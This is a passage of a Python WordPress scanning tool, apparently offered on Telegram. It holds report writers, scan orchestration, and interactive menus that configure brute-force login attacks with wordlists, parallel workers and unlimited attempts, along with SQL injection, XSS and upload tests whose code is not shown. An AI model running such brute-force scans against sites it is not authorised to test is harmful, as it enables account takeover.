                print(f"{Fore.RED}║ {i+1:2d}. {category}: {finding_text}{' ' * (65 - len(f'{category}: {finding_text}'))} ║{Style.RESET_ALL}")
            
            if len(critical_findings) > 15:
                print(f"{Fore.RED}║ ... and {len(critical_findings) - 15} more findings{' ' * 43} ║{Style.RESET_ALL}")
            
            print(f"{Fore.RED}╚{'═' * 70}╝{Style.RESET_ALL}")
        
        else:
            print(f"\n{Fore.GREEN}[+] No critical security findings detected!{Style.RESET_ALL}")

    def generate_text_report(self):
        """Generate detailed text report"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        txt_filename = os.path.join(self.reports_dir, f"wp_security_report_{timestamp}.txt")
        
        try:
            with open(txt_filename, 'w', encoding='utf-8') as f:
                # Header
                f.write("=" * 80 + "\n")
                f.write("WORDPRESS SECURITY ASSESSMENT REPORT\n")
                f.write("=" * 80 + "\n\n")
                
                # Creator info
                f.write(f"Created by: {self.creator}\n")
                f.write(f"Telegram: {self.telegram}\n")
                f.write(f"Report generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("\n" + "=" * 80 + "\n\n")
                
                # Target information
                f.write("TARGET INFORMATION\n")
                f.write("-" * 40 + "\n")
                f.write(f"URL: {self.base_url}\n")
                f.write(f"User Agent: {self.user_agent}\n")
                f.write(f"Proxy: {self.proxies if self.proxies else 'None'}\n")
                f.write(f"Test Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("\n")
                
                # Executive Summary
                f.write("EXECUTIVE SUMMARY\n")
                f.write("-" * 40 + "\n")
                
                stats = self.results["Test Statistics"]
                f.write(f"Total Tests Performed: {stats['total_tests']}\n")
                f.write(f"Tests Passed: {stats['passed']}\n")
                f.write(f"Tests Failed: {stats['failed']}\n")
                f.write(f"Tests Warning: {stats['warnings']}\n")
                f.write(f"Security Score: {self.results.get('Security Score', 0):.1f}%\n")
                f.write("\n")
                
                # Detailed Findings
                f.write("DETAILED FINDINGS\n")
                f.write("=" * 80 + "\n\n")
                
                categories_order = [
                    "WordPress Detection",
                    "Found Credentials",
                    "Valid Usernames",
                    "Security Headers",
                    "Common Vulnerabilities",
                    "Directory Listing",
                    "XML-RPC Tests",
                    "REST API Tests",
                    "Admin AJAX Tests",
                    "File Upload Tests",
                    "SQL Injection Tests",
                    "XSS Tests",
                    "Admin Panel Tests",
                    "Plugin Detection",
                    "Theme Detection",
                    "SSL_HTTPS Tests",
                    "Cookie Security Tests",
                    "Password Strength Tests",
                    "Login Limits Tests"
                ]
                
                for category in categories_order:
                    items = self.results.get(category, [])
                    if items:
                        f.write(f"\n[{category.upper()}]\n")
                        f.write("-" * 40 + "\n")
                        
                        if isinstance(items, list):
                            for item in items:
                                f.write(f"  • {item}\n")
                        elif isinstance(items, dict):
                            for key, value in items.items():
                                f.write(f"  • {key}: {value}\n")
                        else:
                            f.write(f"  {items}\n")
                
                # Recommendations
                f.write("\n" + "=" * 80 + "\n")
                f.write("SECURITY RECOMMENDATIONS\n")
                f.write("-" * 40 + "\n")
                
                recommendations = []
                
                # Generate recommendations based on findings
                if self.results.get("Found Credentials"):
                    recommendations.append("CHANGE ALL PASSWORDS IMMEDIATELY, especially admin accounts")
                    recommendations.append("Implement two-factor authentication for all user accounts")
                
                if self.results.get("Common Vulnerabilities"):
                    recommendations.append("Remove exposed backup files (wp-config.php.*, debug.log, etc.)")
                    recommendations.append("Update WordPress to the latest version")
                
                if self.results.get("Directory Listing"):
                    recommendations.append("Disable directory listing by adding 'Options -Indexes' to .htaccess")
                    recommendations.append("Remove or protect backup directories")
                
                if self.results.get("XML-RPC Tests"):
                    recommendations.append("Disable XML-RPC if not needed via .htaccess or plugin")
                    recommendations.append("Implement XML-RPC access restrictions")
                
                if self.results.get("REST API Tests"):
                    recommendations.append("Restrict REST API access for sensitive endpoints")
                    recommendations.append("Implement authentication for REST API endpoints")
                
                if not self.base_url.startswith('https://'):
                    recommendations.append("IMPLEMENT HTTPS IMMEDIATELY and redirect all HTTP traffic")
                
                if not recommendations:
                    recommendations.append("Keep WordPress core, plugins, and themes updated regularly")
                    recommendations.append("Implement regular security scans and monitoring")
                    recommendations.append("Use strong, unique passwords for all accounts")
                    recommendations.append("Enable two-factor authentication")
                    recommendations.append("Regularly backup your WordPress site")
                    recommendations.append("Use a Web Application Firewall (WAF)")
                    recommendations.append("Implement security headers (CSP, HSTS, etc.)")
                    recommendations.append("Limit login attempts and implement CAPTCHA")
                    recommendations.append("Remove unused plugins and themes")
                    recommendations.append("Use a security plugin like Wordfence or Sucuri")
                
                for i, rec in enumerate(recommendations, 1):
                    f.write(f"{i:2d}. {rec}\n")
                
                # Footer
                f.write("\n" + "=" * 80 + "\n")
                f.write("END OF REPORT\n")
                f.write("=" * 80 + "\n")
                f.write(f"\nReport generated by WordPress Security Tester v3.5\n")
                f.write(f"Created by: {self.creator} | Telegram: {self.telegram}\n")
            
            self.print_result("SUCCESS", f"Text report saved", txt_filename)
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating text report: {str(e)[:50]}")

    def generate_html_report(self):
        """Generate HTML report"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        html_filename = os.path.join(self.reports_dir, f"wp_security_report_{timestamp}.html")
        
        try:
            stats = self.results["Test Statistics"]
            security_score = self.results.get("Security Score", 0)
            
            # Determine security level color
            if security_score >= 90:
                score_color = "green"
                score_text = "Excellent"
            elif security_score >= 75:
                score_color = "lightgreen"
                score_text = "Good"
            elif security_score >= 60:
                score_color = "orange"
                score_text = "Fair"
            elif security_score >= 40:
                score_color = "darkorange"
                score_text = "Poor"
            else:
                score_color = "red"
                score_text = "Critical"
            
            with open(html_filename, 'w', encoding='utf-8') as f:
                f.write("""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WordPress Security Assessment Report</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            line-height: 1.6;
            margin: 0;
            padding: 20px;
            background-color: #f5f5f5;
        }
        .container {
            max-width: 1200px;
            margin: 0 auto;
            background: white;
            padding: 30px;
            border-radius: 10px;
            box-shadow: 0 0 20px rgba(0,0,0,0.1);
        }
        .header {
            text-align: center;
            border-bottom: 3px solid #333;
            padding-bottom: 20px;
            margin-bottom: 30px;
        }
        .header h1 {
            color: #333;
            margin: 0;
        }
        .header h2 {
            color: #666;
            margin: 10px 0;
        }
        .summary {
            background: #f8f9fa;
            padding: 20px;
            border-radius: 8px;
            margin-bottom: 30px;
            border-left: 5px solid #007bff;
        }
        .score-card {
            text-align: center;
            padding: 20px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border-radius: 10px;
            margin: 20px 0;
        }
        .score-number {
            font-size: 72px;
            font-weight: bold;
            margin: 10px 0;
        }
        .score-text {
            font-size: 24px;
            margin-bottom: 20px;
        }
        .stats-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 20px;
            margin: 30px 0;
        }
        .stat-card {
            background: white;
            padding: 20px;
            border-radius: 8px;
            text-align: center;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
            border-top: 4px solid;
        }
        .stat-card.passed { border-color: #28a745; }
        .stat-card.failed { border-color: #dc3545; }
        .stat-card.warning { border-color: #ffc107; }
        .stat-card.total { border-color: #007bff; }
        .stat-number {
            font-size: 36px;
            font-weight: bold;
            margin: 10px 0;
        }
        .stat-label {
            color: #666;
            font-size: 14px;
            text-transform: uppercase;
            letter-spacing: 1px;
        }
        .section {
            margin: 40px 0;
            padding: 20px;
            background: #f8f9fa;
            border-radius: 8px;
        }
        .section h3 {
            color: #333;
            border-bottom: 2px solid #007bff;
            padding-bottom: 10px;
            margin-top: 0;
        }
        .finding {
            background: white;
            padding: 15px;
            margin: 10px 0;
            border-radius: 5px;
            border-left: 4px solid;
            box-shadow: 0 1px 3px rgba(0,0,0,0.1);
        }
        .finding.success { border-color: #28a745; }
        .finding.warning { border-color: #ffc107; }
        .finding.failed { border-color: #dc3545; }
        .finding.info { border-color: #17a2b8; }
        .finding strong { color: #333; }
        .finding .time { color: #666; font-size: 12px; }
        .finding .details { color: #666; margin-top: 5px; font-size: 14px; }
        .recommendations {
            background: #fff3cd;
            border-left: 5px solid #ffc107;
            padding: 20px;
            margin: 30px 0;
            border-radius: 5px;
        }
        .recommendations h3 {
            color: #856404;
            border-bottom: 2px solid #ffc107;
        }
        .recommendations li {
            margin: 10px 0;
        }
        .footer {
            text-align: center;
            margin-top: 40px;
            padding-top: 20px;
            border-top: 1px solid #ddd;
            color: #666;
            font-size: 14px;
        }
        .critical {
            background: #f8d7da;
            border: 2px solid #dc3545;
            padding: 20px;
            margin: 20px 0;
            border-radius: 8px;
        }
        .critical h3 {
            color: #dc3545;
        }
        @media print {
            body { background: white; }
            .container { box-shadow: none; }
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>WordPress Security Assessment Report</h1>
            <h2>Generated by WordPress Security Tester v3.5</h2>
            <p>Created by: @silent_mimi | Telegram: @silent_mimi</p>
            <p>Report generated: """ + datetime.now().strftime('%Y-%m-%d %H:%M:%S') + """</p>
        </div>
        
        <div class="summary">
            <h2>Target Information</h2>
            <p><strong>URL:</strong> """ + self.base_url + """</p>
            <p><strong>User Agent:</strong> """ + self.user_agent[:50] + """</p>
            <p><strong>Proxy:</strong> """ + (str(self.proxies) if self.proxies else 'None') + """</p>
        </div>
        
        <div class="score-card">
            <h2>Security Score</h2>
            <div class="score-number" style="color: """ + score_color + """;">""" + f"{security_score:.1f}%" + """</div>
            <div class="score-text">""" + score_text + """ Security Level</div>
        </div>
        
        <div class="stats-grid">
            <div class="stat-card total">
                <div class="stat-number">""" + str(stats['total_tests']) + """</div>
                <div class="stat-label">Total Tests</div>
            </div>
            <div class="stat-card passed">
                <div class="stat-number">""" + str(stats['passed']) + """</div>
                <div class="stat-label">Passed</div>
            </div>
            <div class="stat-card failed">
                <div class="stat-number">""" + str(stats['failed']) + """</div>
                <div class="stat-label">Failed</div>
            </div>
            <div class="stat-card warning">
                <div class="stat-number">""" + str(stats['warnings']) + """</div>
                <div class="stat-label">Warnings</div>
            </div>
        </div>
        
        <!-- Critical Findings Section -->
        """)
                
                # Add critical findings if any
                critical_findings = []
                for category, items in self.results.items():
                    if category not in ["Test Statistics", "Security Score"] and items:
                        for item in items:
                            item_str = str(item).lower()
                            if any(keyword in item_str for keyword in ['critical', 'vulnerability', 'valid credentials', 'exposed']):
                                critical_findings.append((category, item))
                
                if critical_findings:
                    f.write("""
        <div class="critical">
            <h3>🚨 CRITICAL FINDINGS</h3>
            <p>The following critical security issues were detected:</p>
            <ul>
                    """)
                    
                    for category, finding in critical_findings[:10]:
                        f.write(f"<li><strong>{category}:</strong> {finding}</li>\n")
                    
                    f.write("""
            </ul>
            <p><strong>Action Required:</strong> These issues must be addressed immediately!</p>
        </div>
                    """)
                
                # Detailed Findings
                f.write("""
        <div class="section">
            <h3>📊 Detailed Test Results</h3>
                """)
                
                # Add findings by category
                categories_to_show = [
                    ("WordPress Detection", "WordPress Detection Results"),
                    ("Found Credentials", "Discovered Credentials"),
                    ("Security Headers", "Security Headers Check"),
                    ("Common Vulnerabilities", "Common Vulnerability Checks"),
                    ("Directory Listing", "Directory Listing Tests"),
                    ("XML-RPC Tests", "XML-RPC Security Tests"),
                    ("REST API Tests", "REST API Security Tests"),
                    ("Admin Panel Tests", "Admin Panel Accessibility")
                ]
                
                for category_key, category_name in categories_to_show:
                    items = self.results.get(category_key, [])
                    if items:
                        f.write(f'<h4>{category_name}</h4>\n')
                        for item in items[:15]:  # Limit to 15 items per category
                            item_str = str(item)
                            # Determine finding type
                            finding_class = "info"
                            if "FAILED" in item_str or "✗" in item_str:
                                finding_class = "failed"
                            elif "WARNING" in item_str or "⚠" in item_str:
                                finding_class = "warning"
                            elif "SUCCESS" in item_str or "✓" in item_str:
                                finding_class = "success"
                            
                            # Clean up the item string
                            clean_item = item_str.replace("[SUCCESS]", "").replace("[FAILED]", "").replace("[WARNING]", "").replace("[INFO]", "")
                            clean_item = clean_item.replace("✓", "").replace("✗", "").replace("⚠", "").strip()
                            
                            f.write(f'<div class="finding {finding_class}">\n')
                            f.write(f'<strong>{clean_item}</strong>\n')
                            f.write('</div>\n')
                
                f.write("""
        </div>
        
        <div class="recommendations">
            <h3>🔒 Security Recommendations</h3>
            <ol>
                <li>Keep WordPress core, plugins, and themes updated to the latest versions</li>
                <li>Implement strong password policies and enable two-factor authentication</li>
                <li>Install and configure a security plugin like Wordfence or Sucuri</li>
                <li>Regularly backup your WordPress site and database</li>
                <li>Use HTTPS and implement HSTS for all traffic</li>
                <li>Limit login attempts and implement CAPTCHA protection</li>
                <li>Remove unused plugins, themes, and user accounts</li>
                <li>Implement proper file permissions (755 for directories, 644 for files)</li>
                <li>Use a Web Application Firewall (WAF) for additional protection</li>
                <li>Regularly audit and monitor your site for suspicious activity</li>
            </ol>
        </div>
        
        <div class="footer">
            <p>Report generated by WordPress Security Tester v3.5</p>
            <p>Created by: @silent_mimi | Telegram: @silent_mimi</p>
            <p>© """ + str(datetime.now().year) + """ - All rights reserved</p>
            <p><em>This report is for security assessment purposes only. Use responsibly.</em></p>
        </div>
    </div>
</body>
</html>
                """)
            
            self.print_result("SUCCESS", f"HTML report saved", html_filename)
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating HTML report: {str(e)[:50]}")

    def run_full_scan(self):
        """Run complete security scan"""
        self.print_banner()
        
        print(f"{Fore.CYAN}[*] Starting comprehensive WordPress security scan...{Style.RESET_ALL}\n")
        print(f"{Fore.YELLOW}[!] This may take several minutes depending on the site and tests...{Style.RESET_ALL}\n")
        
        # Run all security tests
        tests = [
            ("WordPress Detection", self.detect_wordpress),
            ("Login Page Check", self.test_wp_login_exists),
            ("Admin Panel Check", self.test_wp_admin_panel),
            ("Security Headers", self.check_security_headers),
            ("XML-RPC Tests", self.test_xmlrpc),
            ("REST API Tests", self.test_rest_api),
            ("Directory Listing", self.test_directory_listing),
            ("Admin AJAX Tests", self.test_admin_ajax),
            ("Common Vulnerabilities", self.test_common_vulnerabilities),
            ("File Upload Tests", self.test_file_upload_vulnerability),
            ("Password Strength", self.test_password_strength),
            ("Login Limits", self.test_login_limits),
            ("SSL/HTTPS Tests", self.test_ssl_https),
            ("Cookie Security", self.test_cookie_security),
            ("Plugin & Theme Detection", self.detect_plugins_themes),
            ("SQL Injection Tests", self.test_sql_injection),
            ("XSS Tests", self.test_xss_vulnerabilities)
        ]
        
        # Load wordlists if needed
        self.load_wordlists()
        
        for test_name, test_func in tests:
            try:
                test_func()
                time.sleep(0.5)  # Small delay between tests
            except KeyboardInterrupt:
                self.print_result("WARNING", f"Test interrupted by user: {test_name}")
                break
            except Exception as e:
                self.print_result("FAILED", f"Error in {test_name}: {str(e)[:50]}")
        
        # Generate comprehensive report
        self.generate_report()
        
        print(f"\n{Fore.GREEN}[+] Full security scan completed!{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Check the reports directory for detailed results.{Style.RESET_ALL}")

    def interactive_menu(self):
        """Interactive menu for the security tester"""
        while True:
            print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
            print(f"║{'WORDPRESS SECURITY TESTER v3.5':^70}║")
            print(f"║{'Created by: @silent_mimi':^70}║")
            print(f"╠{'═' * 70}╣")
            print(f"║ {Fore.WHITE}1.{Fore.CYAN} Run Full Security Scan{' ' * 45} ║")
            print(f"║ {Fore.WHITE}2.{Fore.CYAN} Brute Force Login Attack{' ' * 43} ║")
            print(f"║ {Fore.WHITE}3.{Fore.CYAN} Check Security Headers{' ' * 45} ║")
            print(f"║ {Fore.WHITE}4.{Fore.CYAN} Test Admin Panel Accessibility{' ' * 36} ║")
            print(f"║ {Fore.WHITE}5.{Fore.CYAN} Load Custom Wordlists{' ' * 47} ║")
            print(f"║ {Fore.WHITE}6.{Fore.CYAN} Test XML-RPC Interface{' ' * 45} ║")
            print(f"║ {Fore.WHITE}7.{Fore.CYAN} Test REST API Security{' ' * 45} ║")
            print(f"║ {Fore.WHITE}8.{Fore.CYAN} Check Directory Listing{' ' * 45} ║")
            print(f"║ {Fore.WHITE}9.{Fore.CYAN} Test Common Vulnerabilities{' ' * 40} ║")
            print(f"║ {Fore.WHITE}10.{Fore.CYAN} Test File Upload Vulnerabilities{' ' * 35} ║")
            print(f"║ {Fore.WHITE}11.{Fore.CYAN} Test SQL Injection{' ' * 48} ║")
            print(f"║ {Fore.WHITE}12.{Fore.CYAN} Test XSS Vulnerabilities{' ' * 43} ║")
            print(f"║ {Fore.WHITE}13.{Fore.CYAN} Detect Plugins & Themes{' ' * 44} ║")
            print(f"║ {Fore.WHITE}14.{Fore.CYAN} Test SSL/HTTPS Configuration{' ' * 39} ║")
            print(f"║ {Fore.WHITE}15.{Fore.CYAN} Show Current Results{' ' * 47} ║")
            print(f"║ {Fore.WHITE}16.{Fore.CYAN} Generate Report{' ' * 51} ║")
            print(f"║ {Fore.WHITE}17.{Fore.CYAN} Configure Settings{' ' * 49} ║")
            print(f"║ {Fore.WHITE}0.{Fore.CYAN} Exit{' ' * 60} ║")
            print(f"╚{'═' * 70}╝{Style.RESET_ALL}")
            
            try:
                choice = input(f"\n{Fore.WHITE}Select option (0-17): {Style.RESET_ALL}").strip()
                
                if choice == '1':
                    self.run_full_scan()
                elif choice == '2':
                    self.brute_force_interactive()
                elif choice == '3':
                    self.check_security_headers()
                elif choice == '4':
                    self.test_wp_admin_panel()
                elif choice == '5':
                    self.load_custom_wordlists_interactive()
                elif choice == '6':
                    self.test_xmlrpc()
                elif choice == '7':
                    self.test_rest_api()
                elif choice == '8':
                    self.test_directory_listing()
                elif choice == '9':
                    self.test_common_vulnerabilities()
                elif choice == '10':
                    self.test_file_upload_vulnerability()
                elif choice == '11':
                    self.test_sql_injection()
                elif choice == '12':
                    self.test_xss_vulnerabilities()
                elif choice == '13':
                    self.detect_plugins_themes()
                elif choice == '14':
                    self.test_ssl_https()
                elif choice == '15':
                    self.show_current_results()
                elif choice == '16':
                    self.generate_report()
                elif choice == '17':
                    self.configure_settings()
                elif choice == '0':
                    print(f"\n{Fore.GREEN}[+] Exiting... Goodbye!{Style.RESET_ALL}")
                    break
                else:
                    print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[!] Operation cancelled{Style.RESET_ALL}")
                continue

    def brute_force_interactive(self):
        """Interactive brute force menu"""
        while True:
            print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
            print(f"║{'BRUTE FORCE ATTACK MENU':^70}║")
            print(f"╠{'═' * 70}╣")
            print(f"║ {Fore.WHITE}1.{Fore.CYAN} Test with loaded username & password lists{' ' * 26} ║")
            print(f"║ {Fore.WHITE}2.{Fore.CYAN} Test specific username with password list{' ' * 26} ║")
            print(f"║ {Fore.WHITE}3.{Fore.CYAN} Test specific password with username list{' ' * 26} ║")
            print(f"║ {Fore.WHITE}4.{Fore.CYAN} Test single username/password combination{' ' * 27} ║")
            print(f"║ {Fore.WHITE}5.{Fore.CYAN} Configure attack parameters{' ' * 43} ║")
            print(f"║ {Fore.WHITE}6.{Fore.CYAN} View loaded wordlists{' ' * 48} ║")
            print(f"║ {Fore.WHITE}7.{Fore.CYAN} Back to main menu{' ' * 50} ║")
            print(f"╚{'═' * 70}╝{Style.RESET_ALL}")
            
            try:
                choice = input(f"\n{Fore.WHITE}Select option (1-7): {Style.RESET_ALL}").strip()
                
                if choice == '1':
                    self.brute_force_login(mode="both")
                elif choice == '2':
                    username = input(f"{Fore.WHITE}Enter username to test: {Style.RESET_ALL}").strip()
                    if username:
                        self.brute_force_login(mode="password_only", specific_username=username)
                    else:
                        print(f"{Fore.RED}[!] Username is required{Style.RESET_ALL}")
                elif choice == '3':
                    password = input(f"{Fore.WHITE}Enter password to test: {Style.RESET_ALL}").strip()
                    if password:
                        self.brute_force_login(mode="username_only", specific_password=password)
                    else:
                        print(f"{Fore.RED}[!] Password is required{Style.RESET_ALL}")
                elif choice == '4':
                    username = input(f"{Fore.WHITE}Enter username: {Style.RESET_ALL}").strip()
                    password = input(f"{Fore.WHITE}Enter password: {Style.RESET_ALL}").strip()
                    if username and password:
                        self.brute_force_login(mode="single", specific_username=username, specific_password=password)
                    else:
                        print(f"{Fore.RED}[!] Both username and password are required{Style.RESET_ALL}")
                elif choice == '5':
                    self.configure_brute_force()
                elif choice == '6':
                    self.show_wordlist_info()
                elif choice == '7':
                    break
                else:
                    print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[!] Operation cancelled{Style.RESET_ALL}")
                continue

    def configure_brute_force(self):
        """Configure brute force parameters"""
        print(f"\n{Fore.CYAN}[*] Configure Brute Force Parameters{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Configuration:{Style.RESET_ALL}")
        print(f"  Max Workers: {self.max_workers}")
        print(f"  Delay: {self.delay}s")
        print(f"  Max Attempts: {self.max_attempts or 'Unlimited'}")
        print(f"  Stop on Success: {self.stop_on_success}")
        
        print(f"\n{Fore.YELLOW}Configuration Options:{Style.RESET_ALL}")
        print(f"  1. Set maximum workers (1-50)")
        print(f"  2. Set delay between requests (0-10 seconds)")
        print(f"  3. Set maximum attempts")
        print(f"  4. Toggle stop on first success")
        print(f"  5. Return to brute force menu")
        
        try:
            choice = input(f"\n{Fore.WHITE}Select option (1-5): {Style.RESET_ALL}").strip()
            
            if choice == '1':
                workers = input("Enter number of workers (1-50): ").strip()
                if workers.isdigit():
                    workers = int(workers)
                    if 1 <= workers <= 50:
                        self.max_workers = workers
                        print(f"{Fore.GREEN}[+] Workers set to: {workers}{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be between 1 and 50{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Invalid number{Style.RESET_ALL}")
            
            elif choice == '2':
                delay = input("Enter delay in seconds (0-10): ").strip()
                try:
                    delay = float(delay)
                    if 0 <= delay <= 10:
                        self.delay = delay
                        print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be between 0 and 10 seconds{Style.RESET_ALL}")
                except:
                    print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
            
            elif choice == '3':
                attempts = input("Enter maximum attempts (0 for unlimited): ").strip()
                if attempts.isdigit():
                    attempts = int(attempts)
                    if attempts >= 0:
                        self.max_attempts = attempts if attempts > 0 else None
                        print(f"{Fore.GREEN}[+] Maximum attempts set to: {attempts if attempts > 0 else 'Unlimited'}{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be 0 or positive{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Invalid number{Style.RESET_ALL}")
            
            elif choice == '4':
                self.stop_on_success = not self.stop_on_success
                status = "Yes" if self.stop_on_success else "No"
                print(f"{Fore.GREEN}[+] Stop on first success: {status}{Style.RESET_ALL}")
            
            elif choice == '5':
                return
            
            else:
                print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
        
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Configuration cancelled{Style.RESET_ALL}")

    def load_custom_wordlists_interactive(self):
        """Load custom wordlists interactively"""
        print(f"\n{Fore.CYAN}[*] Load Custom Wordlists{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Default wordlists location:{Style.RESET_ALL}")
        print(f"  {self.wordlists_dir}")
        
        print(f"\n{Fore.YELLOW}Current directory files:{Style.RESET_ALL}")
        current_files = [f for f in os.listdir('.') if os.path.isfile(f) and f.endswith('.txt')]
        for i, file in enumerate(current_files[:10]):
            print(f"  {i+1}. {file}")
        if len(current_files) > 10:
            print(f"  ... and {len(current_files) - 10} more files")
        
        print(f"\n{Fore.YELLOW}Options:{Style.RESET_ALL}")
        print(f"  1. Enter custom file paths")
        print(f"  2. Use default wordlists")
        print(f"  3. Cancel")
        
        try:
            choice = input(f"\n{Fore.WHITE}Select option (1-3): {Style.RESET_ALL}").strip()
            
            if choice == '1':
                username_file = input(f"{Fore.WHITE}Enter username list file path (or Enter to skip): {Style.RESET_ALL}").strip()
                password_file = input(f"{Fore.WHITE}Enter password list file path (or Enter to skip): {Style.RESET_ALL}").strip()
                
                if username_file or password_file:
                    self.load_wordlists(username_file if username_file else None, 
                                      password_file if password_file else None)
                else:
                    print(f"{Fore.YELLOW}[!] No files specified, using defaults{Style.RESET_ALL}")
                    self.load_wordlists()
            
            elif choice == '2':
                print(f"{Fore.GREEN}[+] Loading default wordlists...{Style.RESET_ALL}")
                self.load_wordlists()
            
            elif choice == '3':
                return
            
            else:
                print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
        
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Operation cancelled{Style.RESET_ALL}")

    def show_wordlist_info(self):
        """Show information about loaded wordlists"""
        print(f"\n{Fore.CYAN}[*] Loaded Wordlists Information{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Usernames:{Style.RESET_ALL}")
        print(f"  Count: {len(self.username_list)}")
        if self.username_list:
            print(f"  Sample: {', '.join(self.username_list[:5])}")
            if len(self.username_list) > 5:
                print(f"  ... and {len(self.username_list) - 5} more")
        
        print(f"\n{Fore.YELLOW}Passwords:{Style.RESET_ALL}")
        print(f"  Count: {len(self.password_list)}")
        if self.password_list:
            print(f"  Sample: {', '.join(self.password_list[:5])}")
            if len(self.password_list) > 5:
                print(f"  ... and {len(self.password_list) - 5} more")
        
        print(f"\n{Fore.YELLOW}Wordlist Files:{Style.RESET_ALL}")
        if os.path.exists(self.wordlists_dir):
            wordlist_files = os.listdir(self.wordlists_dir)
            for file in wordlist_files[:5]:
                print(f"  {file}")
            if len(wordlist_files) > 5:
                print(f"  ... and {len(wordlist_files) - 5} more files")

    def show_current_results(self):
        """Display current test results"""
        print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
        print(f"║{'CURRENT TEST RESULTS':^70}║")
        print(f"╠{'═' * 70}╣{Style.RESET_ALL}")
        
        stats = self.results.get("Test Statistics", {})
        if stats:
            print(f"\n{Fore.YELLOW}[STATISTICS]{Style.RESET_ALL}")
            print(f"  Total Tests: {stats.get('total_tests', 0)}")
            print(f"  Passed: {stats.get('passed', 0)}")
            print(f"  Failed: {stats.get('failed', 0)}")
            print(f"  Warnings: {stats.get('warnings', 0)}")
        
        if self.results.get("Security Score", 0) > 0:
            print(f"  Security Score: {self.results['Security Score']}%")
        
        # Show important findings
        important_categories = [
            "Found Credentials",
            "Valid Usernames",
            "Common Vulnerabilities",
            "Directory Listing",
            "XML-RPC Tests",
            "REST API Tests",
            "Admin Panel Tests"
        ]
        
        for category in important_categories:
            items = self.results.get(category, [])
            if items:
                print(f"\n{Fore.YELLOW}[{category.upper()}]{Style.RESET_ALL}")
                for item in items[:5]:
                    print(f"  • {item}")
                if len(items) > 5:
                    print(f"  ... and {len(items) - 5} more items")

    def configure_settings(self):
        """Configure tool settings"""
        print(f"\n{Fore.CYAN}[*] Configure Settings{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Settings:{Style.RESET_ALL}")
        print(f"  1. Timeout: {self.timeout}s")
        print(f"  2. User Agent: {self.user_agent[:50]}...")
        print(f"  3. Delay: {self.delay}s")
        print(f"  4. Output Directory: {self.output_dir}")
        
        print(f"\n{Fore.YELLOW}Configuration Options:{Style.RESET_ALL}")
        print(f"  1. Change timeout")
        print(f"  2. Change user agent")
        print(f"  3. Change delay")
        print(f"  4. Change output directory")
        print(f"  5. Back to main menu")
        
        try:
            choice = input(f"\n{Fore.WHITE}Select option (1-5): {Style.RESET_ALL}").strip()
            
            if choice == '1':
                timeout = input("Enter timeout in seconds (1-60): ").strip()
                if timeout.isdigit():
                    timeout = int(timeout)
                    if 1 <= timeout <= 60:
                        self.timeout = timeout
                        print(f"{Fore.GREEN}[+] Timeout set to: {timeout}s{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be between 1 and 60 seconds{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Invalid number{Style.RESET_ALL}")
            
            elif choice == '2':
                user_agent = input("Enter custom user agent (or Enter for default): ").strip()
                if user_agent:
                    self.user_agent = user_agent
                    self.session.headers.update({'User-Agent': user_agent})
                    print(f"{Fore.GREEN}[+] User agent updated{Style.RESET_ALL}")
                else:
                    default_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
                    self.user_agent = default_ua
                    self.session.headers.update({'User-Agent': default_ua})
                    print(f"{Fore.GREEN}[+] Reset to default user agent{Style.RESET_ALL}")
            
            elif choice == '3':
                delay = input("Enter delay in seconds (0-5): ").strip()
                try:
                    delay = float(delay)
                    if 0 <= delay <= 5:
                        self.delay = delay
                        print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be between 0 and 5 seconds{Style.RESET_ALL}")
                except:
                    print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
            
            elif choice == '4':
                new_dir = input("Enter new output directory path: ").strip()
                if new_dir:
                    try:
                        os.makedirs(new_dir, exist_ok=True)
                        self.output_dir = new_dir
                        self.wordlists_dir = os.path.join(new_dir, "wordlists")
                        self.reports_dir = os.path.join(new_dir, "reports")
                        os.makedirs(self.wordlists_dir, exist_ok=True)
                        os.makedirs(self.reports_dir, exist_ok=True)
